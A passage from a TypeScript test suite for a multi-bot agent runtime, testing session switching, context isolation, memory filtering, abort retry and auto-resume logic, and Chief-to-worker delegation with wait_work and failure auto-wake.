		//    Run Routine2 FIRST after reconnect -> MUST NOT overwrite session_file:chat with latestRoutineFile!
		const latestChiefSession = () => supervisor.sessions.filter(s => s.botId === chief.id).at(-1)!;
		latestChiefSession().close();
		const r2 = await runtime.runRoutine(routine);
		await waitFor(() => store.getRun(r2.id)?.state === "succeeded");
		expect(store.getSetting(`session_file:${chief.id}:chat`)).toBe(dmSessionFile);

		// 4) Close session again, then send short DM follow-up "你弄一下吧" ->
		//    MUST switch_session(dmSessionFile) WITH provider/modelId from bot.model (P0-4),
		//    include grounding-rule, and omit raw briefing excerpt!
		switchSessionCalls.length = 0;
		latestChiefSession().close();
		const dm2 = await runtime.sendMessage(chief.id, "你弄一下吧");
		await waitFor(() => store.getRun(dm2.id)?.state === "succeeded");
		const dm2Sent = promptByFile.at(-1)!;
		expect(dm2Sent.file).toBe(dmSessionFile);
		expect(switchSessionCalls.at(-1)).toEqual({
			sessionPath: dmSessionFile,
			provider: "anthropic",
			modelId: "claude-sonnet-4",
		});
		expect(store.getSetting(`session_file:${chief.id}:chat`)).toBe(dmSessionFile);
		expect(dm2Sent.message).toContain("grounding-rule:");
		expect(dm2Sent.message).toContain("Morning Fraud Radar Digest");
		expect(dm2Sent.message).not.toContain("RAW_BRIEFING_EXCERPT_DO_NOT_HIJACK_SHORT_DM");

		// Add auto-extract + explicit user memory while session is warm -> next DM turn filters auto-extract
		// from unprompted Recent Memory Updates while preserving explicit user memories!
		store.addMemoryItem({
			scope: "bot",
			scopeId: chief.id,
			content: "AUTO_EXTRACT_SENTINEL_WARM_NOISE_999",
			kind: "procedure",
			pinned: false,
			author: "auto-extract",
		});
		store.addMemoryItem({
			scope: "bot",
			scopeId: chief.id,
			content: "EXPLICIT_USER_PREFERENCE_KEEP_ME_777",
			kind: "preference",
			pinned: false,
			author: "user",
		});
		const dm2Warm = await runtime.sendMessage(chief.id, "可以了?");
		await waitFor(() => store.getRun(dm2Warm.id)?.state === "succeeded");
		expect(promptByFile.at(-1)!.message).not.toContain("AUTO_EXTRACT_SENTINEL_WARM_NOISE_999");
		expect(promptByFile.at(-1)!.message).toContain("EXPLICIT_USER_PREFERENCE_KEEP_ME_777");

		// 4b) P0-2: Core switch_session returning { success: true, data: { cancelled: true } } MUST NOT reuse previous scope!
		latestChiefSession().close();
		cancelNextSwitchSession = true;
		const dmCancelled = await runtime.sendMessage(chief.id, "check after cancelled switch");
		await waitFor(() => store.getRun(dmCancelled.id)?.state === "succeeded");
		const newDmAfterCancel = store.getSetting(`session_file:${chief.id}:chat`)!;
		expect(newDmAfterCancel).not.toBe(latestRoutineFile);
		expect(promptByFile.at(-1)?.file).toBe(newDmAfterCancel);
		// Restore original dmSessionFile pointer for remaining assertions
		store.setSetting(`session_file:${chief.id}:chat`, dmSessionFile!);

		// 5) Close session again -> compactBotContext MUST restore dmSessionFile (with model) before compacting,
		//    and P1-3: the very next pure-text DM turn MUST NOT call switch_leaf (never un-compacts the session!).
		latestChiefSession().close();
		const compactSnap = await runtime.compactBotContext(chief.id);
		expect(compactSnap).not.toBeNull();
		const compactSession = latestChiefSession();
		expect(
			compactSession.sent
				.filter(f => f.type === "switch_session")
				.map(f => ({ type: f.type, sessionPath: (f as { sessionPath?: string }).sessionPath })),
		).toContainEqual({ type: "switch_session", sessionPath: dmSessionFile });
		expect(store.getSetting(`session_file:${chief.id}:chat`)).toBe(dmSessionFile);

		treeActiveLeafId = "asst-pre-compact-1";
		advisorAction = "expand";
		switchLeafCalls.length = 0;
		const dmPostCompact = await runtime.sendMessage(
			chief.id,
			"How should we verify post-compaction VPN failover stability?",
		);
		await waitFor(() => store.getRun(dmPostCompact.id)?.state === "succeeded");
		expect(switchLeafCalls).toEqual([]);

		// 6) Close session again -> askBotAside MUST switch_session back to dmSessionFile before running btw!
		advisorAction = "silent";
		latestChiefSession().close();
		const emittedBeforeAside = emitted.length;
		runtime.askBotAside(chief.id, "What proxy port did we configure?");
		await waitFor(() =>
			emitted
				.slice(emittedBeforeAside)
				.some(e => e.type === "bot.aside.updated" && e.botId === chief.id && e.aside.status === "complete"),
		);
		const asideComplete = emitted
			.slice(emittedBeforeAside)
			.find(e => e.type === "bot.aside.updated" && e.botId === chief.id && e.aside.status === "complete");
		expect(asideComplete?.type === "bot.aside.updated" && asideComplete.aside.answer).toBe(
			`aside-from:${dmSessionFile}`,
		);

		// 7) Shadow Advisor clean rewind via switch_leaf on pure-text Pass 1 vs fallback when Pass 1 used tools,
		//    Pass-2 empty fallback restoring Pass-1 leaf (P1-2), and mid-turn steer disabling rewind (P1-1)!
		treeActiveLeafId = "asst-leaf-42";
		pass1CompletedLeafId = "asst-pass1-leaf-43";
		advisorAction = "expand";
		emitPass1ToolCall = false;
		switchLeafCalls.length = 0;
		const dm3 = await runtime.sendMessage(
			chief.id,
			"How should we harden our DeepSeek VPN proxy failover and leak protection?",
		);
		await waitFor(() => store.getRun(dm3.id)?.state === "succeeded");
		expect(switchLeafCalls).toEqual([{ entryId: "asst-leaf-42", summarize: false }]);
		const dm3Pass2 = promptByFile.at(-1)!;
		expect(dm3Pass2.message).toContain("How should we harden our DeepSeek VPN proxy failover");
		expect(dm3Pass2.message).toContain("INTERNAL BEHIND-THE-SCENES REFINEMENT NOTE");
		expect(dm3Pass2.message).toContain("DNS leaks");

		// 7b) P1-2: Pass 2 returns empty text after switch_leaf(preTurnLeafId) -> MUST restore pass1CompletedLeafId!
		switchLeafCalls.length = 0;
		treeActiveLeafId = "asst-leaf-50";
		pass1CompletedLeafId = "asst-pass1-leaf-51";
		returnEmptyPass2 = true;
		const dmEmptyPass2 = await runtime.sendMessage(
			chief.id,
			"Explain all DeepSeek VPN split-tunnel failover paths in full detail.",
		);
		await waitFor(() => store.getRun(dmEmptyPass2.id)?.state === "succeeded");
		returnEmptyPass2 = false;
		expect(switchLeafCalls).toEqual([
			{ entryId: "asst-leaf-50", summarize: false },
			{ entryId: "asst-pass1-leaf-51", summarize: false },
		]);

		// 7c) P1-1: Mid-turn steerActiveRun MUST disable switch_leaf rewind & feed steered intent to Shadow Advisor!
		switchLeafCalls.length = 0;
		advisorQuestions.length = 0;
		treeActiveLeafId = "asst-leaf-60";
		pass1CompletedLeafId = "asst-pass1-leaf-61";
		const steerPass1Gate = Promise.withResolvers<void>();
		holdNextPass1Gate = steerPass1Gate;
		const dmSteer = await runtime.sendMessage(
			chief.id,
			"Design a resilient DeepSeek VPN proxy topology for macOS and Linux.",
		);
		await waitFor(() => promptByFile.at(-1)?.message.includes("Design a resilient DeepSeek VPN") ?? false);
		await runtime.steerActiveRun(chief.id, "Also include WireGuard fallback requirements.");
		steerPass1Gate.resolve();
		await waitFor(() => store.getRun(dmSteer.id)?.state === "succeeded");
		expect(switchLeafCalls).toEqual([]);
		expect(advisorQuestions.some(q => q.includes("WireGuard fallback requirements"))).toBe(true);

		// 7d) Pass 1 executes a tool -> MUST NOT call switch_leaf (preserves tool results) and uses refinement steer!
		switchLeafCalls.length = 0;
		emitPass1ToolCall = true;
		pass1ToolEmitted = false;
		const dm4 = await runtime.sendMessage(
			chief.id,
			"Verify vpn.conf proxy settings and outline all leak scenarios in detail.",
		);
		await waitFor(() => store.getRun(dm4.id)?.state === "succeeded");
		expect(switchLeafCalls).toEqual([]);
		const dm4Pass2 = promptByFile.at(-1)!;
		expect(dm4Pass2.message).toContain("INTERNAL BEHIND-THE-SCENES REFINEMENT NOTE");
		expect(dm4Pass2.message).not.toContain("Verify vpn.conf proxy settings");
	});

	test("Context Isolation P1 #6: adopts Windows legacy DM session path via path.win32.dirname and falls back when open_session rejects provider/modelId", async () => {
		const store = new SqliteBotStore(":memory:");
		const events = new BotEventBus();
		const supervisor = new FakeSupervisor();
		const runtime = new BotRuntime(store, supervisor as unknown as SupervisorClient, events, {
			hostBackend: "native",
			hostPlatform: "win32",
		});
		try {
			const chief = store.ensureChiefBot();
			store.updateBot(chief.id, { model: "anthropic/claude-sonnet-4-20250514" });
			// Seed a completed legacy DM turn (no routines/groups/threads) so isPureLegacyDmBot(chief.id) === true
			const priorDmRun = store.createRun(chief.id, "message");
			store.updateRun(priorDmRun.id, {
				state: "succeeded",
				startedAt: Date.now() - 2_000,
				endedAt: Date.now() - 1_000,
			});
			store.addMessage(chief.id, "user", "Pre-upgrade DM message", priorDmRun.id, { source: "chat" });
			store.addMessage(chief.id, "assistant", "Pre-upgrade DM reply", priorDmRun.id, { source: "chat" });

			const openSessionCalls: Array<Record<string, unknown>> = [];
			const setModelCalls: Array<Record<string, unknown>> = [];
			const winInitFile = "C:\\data\\sessions\\s1.jsonl";
			const winAdoptedFile = "C:\\data\\sessions\\legacy-dm.jsonl";

			supervisor.connectExec = async (_bot, _routineToken, onFrame) => {
				const sent: PromptFrame[] = [];
				const session: FakeExecSession = {
					botId: chief.id,
					sent,
					closed: false,
					emit(frame: unknown) {
						onFrame(frame);
					},
					send(frame: object) {
						const rec = frame as Record<string, unknown>;
						sent.push(rec as PromptFrame);
						const id = typeof rec.id === "string" ? rec.id : undefined;
						if (rec.type === "get_state") {
							queueMicrotask(() =>
								onFrame({
									type: "response",
									id,
									success: true,
									data: { sessionFile: winInitFile, messageCount: 0 },
								}),
							);
							return;
						}
						if (rec.type === "open_session") {
							openSessionCalls.push(rec);
							if ("provider" in rec || "modelId" in rec) {
								queueMicrotask(() =>
									onFrame({
										type: "response",
										id,
										success: false,
										error: "Unknown parameter: provider",
									}),
								);
								return;
							}
							queueMicrotask(() =>
								onFrame({
									type: "response",
									id,
									success: true,
									data: { sessionFile: winAdoptedFile },
								}),
							);
							return;
						}
						if (rec.type === "set_model") {
							setModelCalls.push(rec);
							queueMicrotask(() => onFrame({ type: "response", id, success: true, data: {} }));
							return;
						}
						if (rec.type === "get_session_stats") {
							queueMicrotask(() =>
								onFrame({ type: "response", id, success: true, data: { totalTokens: 0, cost: 0 } }),
							);
							return;
						}
						if (rec.type === "prompt") {
							queueMicrotask(() => {
								onFrame({ type: "response", id, success: true, data: {} });
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "Adopted Windows DM." }] },
								});
								onFrame({ type: "prompt_result", id, status: "completed" });
								onFrame({ type: "session_settled" });
							});
							return;
						}
						if (id) {
							queueMicrotask(() => onFrame({ type: "response", id, success: true, data: {} }));
						}
					},
					close() {
						this.closed = true;
					},
				};
				queueMicrotask(() => onFrame({ type: "ready" }));
				return session;
			};

			const run = await runtime.sendMessage(chief.id, "Continue legacy Windows DM");
			await waitFor(() => store.getRun(run.id)?.state === "succeeded");

			expect(openSessionCalls).toHaveLength(2);
			expect(openSessionCalls[0]?.sessionDir).toBe("C:\\data\\sessions");
			expect(openSessionCalls[0]?.provider).toBe("anthropic");
			expect(openSessionCalls[0]?.modelId).toBe("claude-sonnet-4-20250514");
			expect(openSessionCalls[1]?.sessionDir).toBe("C:\\data\\sessions");
			expect("provider" in (openSessionCalls[1] ?? {})).toBe(false);
			expect(setModelCalls).toContainEqual(
				expect.objectContaining({
					type: "set_model",
					provider: "anthropic",
					modelId: "claude-sonnet-4-20250514",
				}),
			);
			expect(store.getSetting(`session_file:${chief.id}:chat`)).toBe(winAdoptedFile);
		} finally {
			await runtime.dispose();
			store.close();
		}
	});

	test("Layer 1: retries uncancelled prompt_result aborted automatically while never retrying user-cancelled runs", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ retryBaseDelayMs: 5 });
		const bot = store.createBot({ name: "Abort Retry Bot" });
		const promptIds: string[] = [];
		const promptMessages: string[] = [];
		const cancelHoldGate = Promise.withResolvers<void>();

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-abort.jsonl`;
			const sent: PromptFrame[] = [];
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent,
				closed: false,
				emit(frame: unknown) {
					onFrame(frame);
				},
				send(frame: object) {
					const rec = frame as PromptFrame & { sessionPath?: string };
					sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "abort") return;
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked in test" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					promptIds.push(id);
					promptMessages.push(rec.message);
					const callNum = promptIds.length;
					if (callNum === 1) {
						// Unexpected uncancelled stream abort with non-pattern error message: Layer 1 MUST mark retryable.
						queueMicrotask(() =>
							onFrame({
								type: "prompt_result",
								id,
								status: "aborted",
								error: { message: "Upstream model aborted mid-response" },
							}),
						);
						return;
					}
					if (callNum === 2) {
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Recovered after abort" }] },
							});
							onFrame({ type: "prompt_result", id, status: "completed" });
						});
						return;
					}
					// Call 3: hold until user cancels, then emit prompt_result { status: "aborted" }.
					void cancelHoldGate.promise.then(() => {
						onFrame({ type: "prompt_result", id, status: "aborted" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		// 1a) Uncancelled abort retries automatically and succeeds on attempt 2.
		const run1 = await runtime.sendMessage(bot.id, "Check prod metrics");
		await waitFor(() => store.getRun(run1.id)?.state === "succeeded");
		expect(promptIds).toHaveLength(2);
		expect(
			emitted.some(
				e =>
					e.type === "run.updated" &&
					e.run.id === run1.id &&
					e.run.retryAttempt === 1 &&
					e.run.retryMaxAttempts === 3,
			),
		).toBe(true);
		expect(store.listAudit(bot.id).some(a => a.action === "run.retry" && a.runId === run1.id)).toBe(true);
		expect(
			store.listMessages(bot.id).some(m => m.role === "assistant" && m.content === "Recovered after abort"),
		).toBe(true);

		// 1b) User-cancelled run receiving prompt_result { status: "aborted" } MUST NOT retry.
		const run2 = await runtime.sendMessage(bot.id, "Long task to cancel");
		await waitFor(() => promptIds.length === 3);
		await runtime.cancelRun(run2.id);
		cancelHoldGate.resolve();
		await waitFor(() => store.getRun(run2.id)?.state === "cancelled");
		await Bun.sleep(40);
		expect(promptIds).toHaveLength(3);
		expect(store.listAudit(bot.id).some(a => a.action === "run.retry" && a.runId === run2.id)).toBe(false);
	});

	test("Layer 2: executes 1 bounded mid-run continuation retry ([System Auto-Resume]) after completed tool steps without wiping session context", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ retryBaseDelayMs: 5 });
		const bot = store.createBot({ name: "Worker Resume Bot" });
		const receivedPrompts: string[] = [];
		let sessionOpenCount = 0;

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			sessionOpenCount += 1;
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-resume-${sessionOpenCount}.jsonl`;
			const sent: PromptFrame[] = [];
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent,
				closed: false,
				emit(frame: unknown) {
					onFrame(frame);
				},
				send(frame: object) {
					const rec = frame as PromptFrame & { sessionPath?: string };
					sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "abort") return;
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked in test" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					receivedPrompts.push(rec.message);
					const callNum = receivedPrompts.length;
					if (callNum === 1) {
						// Run 1 attempt 1: executes a tool step to completion, then hits unexpected abort.
						queueMicrotask(() => {
							onFrame({
								type: "tool_execution_start",
								toolCallId: "tc-resume-1",
								toolName: "read",
								args: { path: "README.md" },
							});
							onFrame({
								type: "tool_execution_end",
								toolCallId: "tc-resume-1",
								toolName: "read",
								isError: false,
								result: "README contents",
							});
							onFrame({ type: "prompt_result", id, status: "aborted" });
						});
						return;
					}
					if (callNum === 2) {
						// Run 1 continuation retry: delivers final answer cleanly on same live session.
						queueMicrotask(() => {
							onFrame({
								type: "message_end",
								message: {
									role: "assistant",
									content: [{ type: "text", text: "Finished after auto-resume" }],
								},
							});
							onFrame({ type: "prompt_result", id, status: "completed" });
						});
						return;
					}
					if (callNum === 3) {
						// Run 2 attempt 1: completes a tool step, then aborts.
						queueMicrotask(() => {
							onFrame({
								type: "tool_execution_start",
								toolCallId: "tc-resume-2",
								toolName: "bash",
								args: { command: "ls" },
							});
							onFrame({
								type: "tool_execution_end",
								toolCallId: "tc-resume-2",
								toolName: "bash",
								isError: false,
								result: "ok",
							});
							onFrame({ type: "prompt_result", id, status: "aborted" });
						});
						return;
					}
					// Run 2 continuation retry (call 4): aborts AGAIN -> must stop after max 1 continuation retry!
					queueMicrotask(() => {
						onFrame({ type: "prompt_result", id, status: "aborted" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		// 2a) Succeeds on bounded continuation retry without closing live session.
		const run1 = await runtime.sendMessage(bot.id, "Analyze README and summarize");
		await waitFor(() => store.getRun(run1.id)?.state === "succeeded");
		expect(receivedPrompts).toHaveLength(2);
		expect(receivedPrompts[1]).toContain("[System Auto-Resume]");
		expect(receivedPrompts[1]).toContain("Bot run aborted.");
		expect(sessionOpenCount).toBe(1);
		expect(store.listToolStepsForRun(run1.id)).toHaveLength(1);
		expect(store.listToolStepsForRun(run1.id)[0]?.state).toBe("succeeded");
		expect(store.listAudit(bot.id).some(a => a.action === "run.resume_retry" && a.runId === run1.id)).toBe(true);
		expect(
			emitted.some(
				e =>
					e.type === "run.updated" &&
					e.run.id === run1.id &&
					e.run.retryAttempt === 1 &&
					e.run.retryMaxAttempts === 1,
			),
		).toBe(true);
		expect(
			store.listMessages(bot.id).some(m => m.role === "assistant" && m.content === "Finished after auto-resume"),
		).toBe(true);

		// 2b) Stops after max 1 continuation retry when continuation attempt also fails.
		const run2 = await runtime.sendMessage(bot.id, "Second task that fails twice");
		await waitFor(() => store.getRun(run2.id)?.state === "failed");
		await Bun.sleep(30);
		expect(receivedPrompts).toHaveLength(4);
		expect(receivedPrompts[3]).toContain("[System Auto-Resume]");
		const run2ResumeAudits = store
			.listAudit(bot.id)
			.filter(a => a.action === "run.resume_retry" && a.runId === run2.id);
		expect(run2ResumeAudits).toHaveLength(1);
	});

	test("Layer 3: multi-ref wait_work wakes Chief immediately when W1 fails while W2 keeps running (and respects wait_for_all)", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0, retryBaseDelayMs: 5 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker1 = store.createBot({ name: "Worker1" });
		const worker2 = store.createBot({ name: "Worker2" });

		const chiefGate1 = Promise.withResolvers<void>();
		const w1FailGate = Promise.withResolvers<void>();
		const w2SlowGate = Promise.withResolvers<void>();
		const chiefGate2 = Promise.withResolvers<void>();
		const w3FailGate = Promise.withResolvers<void>();
		const w4SlowGate = Promise.withResolvers<void>();

		let worker1PromptCount = 0;
		let worker2PromptCount = 0;
		let chiefPromptCount = 0;

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-wait.jsonl`;
			const sent: PromptFrame[] = [];
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent,
				closed: false,
				emit(frame: unknown) {
					onFrame(frame);
				},
				send(frame: object) {
					const rec = frame as PromptFrame & { sessionPath?: string };
					sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "abort") return;
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked in test" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					supervisor.prompts.push(rec.message);
					if (targetBot.id === chief.id) {
						chiefPromptCount += 1;
						const gate = chiefPromptCount === 1 ? chiefGate1.promise : chiefGate2.promise;
						void gate.then(() => {
							onFrame({
								type: "message_end",
								message: {
									role: "assistant",
									content: [{ type: "text", text: `chief-done-${chiefPromptCount}` }],
								},
							});
							onFrame({ type: "prompt_result", id, status: "completed" });
						});
						return;
					}
					if (targetBot.id === worker1.id) {
						worker1PromptCount += 1;
						const gate = worker1PromptCount === 1 ? w1FailGate.promise : w3FailGate.promise;
						void gate.then(() => {
							onFrame({
								type: "prompt_result",
								id,
								status: "failed",
								error: { message: "Worker1 upstream crash", retryable: false },
							});
						});
						return;
					}
					if (targetBot.id === worker2.id) {
						worker2PromptCount += 1;
						const gate = worker2PromptCount === 1 ? w2SlowGate.promise : w4SlowGate.promise;
						void gate.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Worker2 finished cleanly" }] },
							});
							onFrame({ type: "prompt_result", id, status: "completed" });
						});
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const parseToolJson = (sess: FakeExecSession, callId: string): Record<string, unknown> => {
			const frame = sess.sent.find(f => f.type === "host_tool_result" && f.id === callId) as {
				result?: { content?: Array<{ text?: string }> };
			};
			return JSON.parse(frame.result?.content?.[0]?.text ?? "{}") as Record<string, unknown>;
		};

		// 3a) Default wait_work([W1, W2]): wakes IMMEDIATELY when W1 fails while W2 stays running!
		const run1 = await runtime.sendMessage(chief.id, "Coordinate W1 and W2");
		await waitFor(() => chiefPromptCount === 1);
		const chiefSess = supervisor.sessions.find(s => s.botId === chief.id)!;

		chiefSess.emit({
			type: "host_tool_call",
			id: "disp-w1",
			toolName: "dispatch_work",
			arguments: { to: "Worker1", goal: "Fast failing job" },
		});
		chiefSess.emit({
			type: "host_tool_call",
			id: "disp-w2",
			toolName: "dispatch_work",
			arguments: { to: "Worker2", goal: "Slow healthy job" },
		});
		await waitFor(
			() =>
				chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "disp-w1") &&
				chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "disp-w2"),
		);
		const w1Ref = String(parseToolJson(chiefSess, "disp-w1").workRef);
		const w2Ref = String(parseToolJson(chiefSess, "disp-w2").workRef);
		await waitFor(() => worker1PromptCount === 1 && worker2PromptCount === 1);

		chiefSess.emit({
			type: "host_tool_call",
			id: "wait-early",
			toolName: "wait_work",
			arguments: { work_refs: [w1Ref, w2Ref] },
		});
		await Bun.sleep(20);

		// Fail W1 while W2 is still blocked on w2SlowGate!
		w1FailGate.resolve();
		await waitFor(() => chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "wait-early"));
		const earlyPayload = parseToolJson(chiefSess, "wait-early") as {
			results: Array<{ workRef: string; to?: string; state: string; result?: string }>;
		};
		expect(earlyPayload.results).toEqual([
			{ workRef: w1Ref, to: "Worker1", state: "failed", result: "Worker1 upstream crash" },
			{ workRef: w2Ref, to: "Worker2", state: "running" },
		]);
		// Because wait_work was actively watching W1, Layer 4 MUST NOT enqueue a duplicate auto-wake!
		expect(store.listAudit(chief.id).some(a => a.action === "delegation.auto_recover_wake")).toBe(false);
		// W2 MUST still be running undisturbed, and finish cleanly once w2SlowGate resolves.
		expect(store.listDelegations().find(d => d.workRef === w2Ref)?.state).toBe("running");
		w2SlowGate.resolve();
		await waitFor(() => store.listDelegations().find(d => d.workRef === w2Ref)?.state === "done");
		chiefGate1.resolve();
		await waitFor(() => store.getRun(run1.id)?.state === "succeeded");

		// 3b) wait_work([W3, W4], { wait_for_all: true }) waits for W4 even after W3 fails early.
		const run2 = await runtime.sendMessage(chief.id, "Coordinate W3 and W4 wait_for_all");
		await waitFor(() => chiefPromptCount === 2);
		chiefSess.emit({
			type: "host_tool_call",
			id: "disp-w3",
			toolName: "dispatch_work",
			arguments: { to: "Worker1", goal: "Fail early under wait_for_all" },
		});
		chiefSess.emit({
			type: "host_tool_call",
			id: "disp-w4",
			toolName: "dispatch_work",
			arguments: { to: "Worker2", goal: "Settle under wait_for_all" },
		});
		await waitFor(
			() =>
				chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "disp-w3") &&
				chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "disp-w4"),
		);
		const w3Ref = String(parseToolJson(chiefSess, "disp-w3").workRef);
		const w4Ref = String(parseToolJson(chiefSess, "disp-w4").workRef);
		await waitFor(() => worker1PromptCount === 2 && worker2PromptCount === 2);

		chiefSess.emit({
			type: "host_tool_call",
			id: "wait-all",
			toolName: "wait_work",
			arguments: { work_refs: [w3Ref, w4Ref], wait_for_all: true },
		});
		await Bun.sleep(20);
		w3FailGate.resolve();
		await waitFor(() => store.listDelegations().find(d => d.workRef === w3Ref)?.state === "failed");
		await Bun.sleep(30);
		expect(chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "wait-all")).toBe(false);

		w4SlowGate.resolve();
		await waitFor(() => chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "wait-all"));
		const allPayload = parseToolJson(chiefSess, "wait-all") as {
			results: Array<{ workRef: string; to?: string; state: string; result?: string }>;
		};
		expect(allPayload.results).toEqual([
			{ workRef: w3Ref, to: "Worker1", state: "failed", result: "Worker1 upstream crash" },
			{ workRef: w4Ref, to: "Worker2", state: "done", result: "Worker2 finished cleanly" },
		]);
		chiefGate2.resolve();
		await waitFor(() => store.getRun(run2.id)?.state === "succeeded");
	});

	test("Layer 4: unwatched async dispatch_work failure auto-wakes Chief with [Delegation Failure Notice] and caps recoveries at 2", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0, retryBaseDelayMs: 5 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker1 = store.createBot({ name: "Worker1" });
		const worker2 = store.createBot({ name: "Worker2" });

		const chiefPrompts: string[] = [];
		const worker1FailGates = [
			Promise.withResolvers<void>(),
			Promise.withResolvers<void>(),
			Promise.withResolvers<void>(),
		];
		const worker2Gate = Promise.withResolvers<void>();
		let worker1Calls = 0;

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-auto-wake.jsonl`;
			const sent: PromptFrame[] = [];
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent,
				closed: false,
				emit(frame: unknown) {
					onFrame(frame);
				},
				send(frame: object) {
					const rec = frame as PromptFrame & { sessionPath?: string };
					sent.push(rec);
					const id = typeof rec.id === "string" ? rec.id : undefined;
					if (rec.type === "abort") return;
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked in test" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					if (targetBot.id === chief.id) {
						chiefPrompts.push(rec.message);
						const turnIdx = chiefPrompts.length;
						const finishTurn = (reply: string) => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: reply }] },
							});
							onFrame({ type: "prompt_result", id, status: "completed" });
						};
						queueMicrotask(() => {
							if (turnIdx === 1) {
								// Initial turn: dispatch W1 (Worker1) and W2 (Worker2) without wait_work, then complete.
								onFrame({
									type: "host_tool_call",
									id: "auto-disp-1",
									toolName: "dispatch_work",
									arguments: { to: "Worker1", goal: "Fetch sales report" },
								});
								onFrame({
									type: "host_tool_call",
									id: "auto-disp-2",
									toolName: "dispatch_work",
									arguments: { to: "Worker2", goal: "Fetch inventory report" },
								});
								void waitFor(
									() =>
										sent.some(f => f.type === "host_tool_result" && f.id === "auto-disp-1") &&
										sent.some(f => f.type === "host_tool_result" && f.id === "auto-disp-2"),
								).then(() => finishTurn("Dispatched sales and inventory workers."));
								return;
							}
							if (turnIdx === 2 || turnIdx === 3) {
								// Recovery wakeups #1 and #2: re-dispatch replacement task to Worker1 without wait_work.
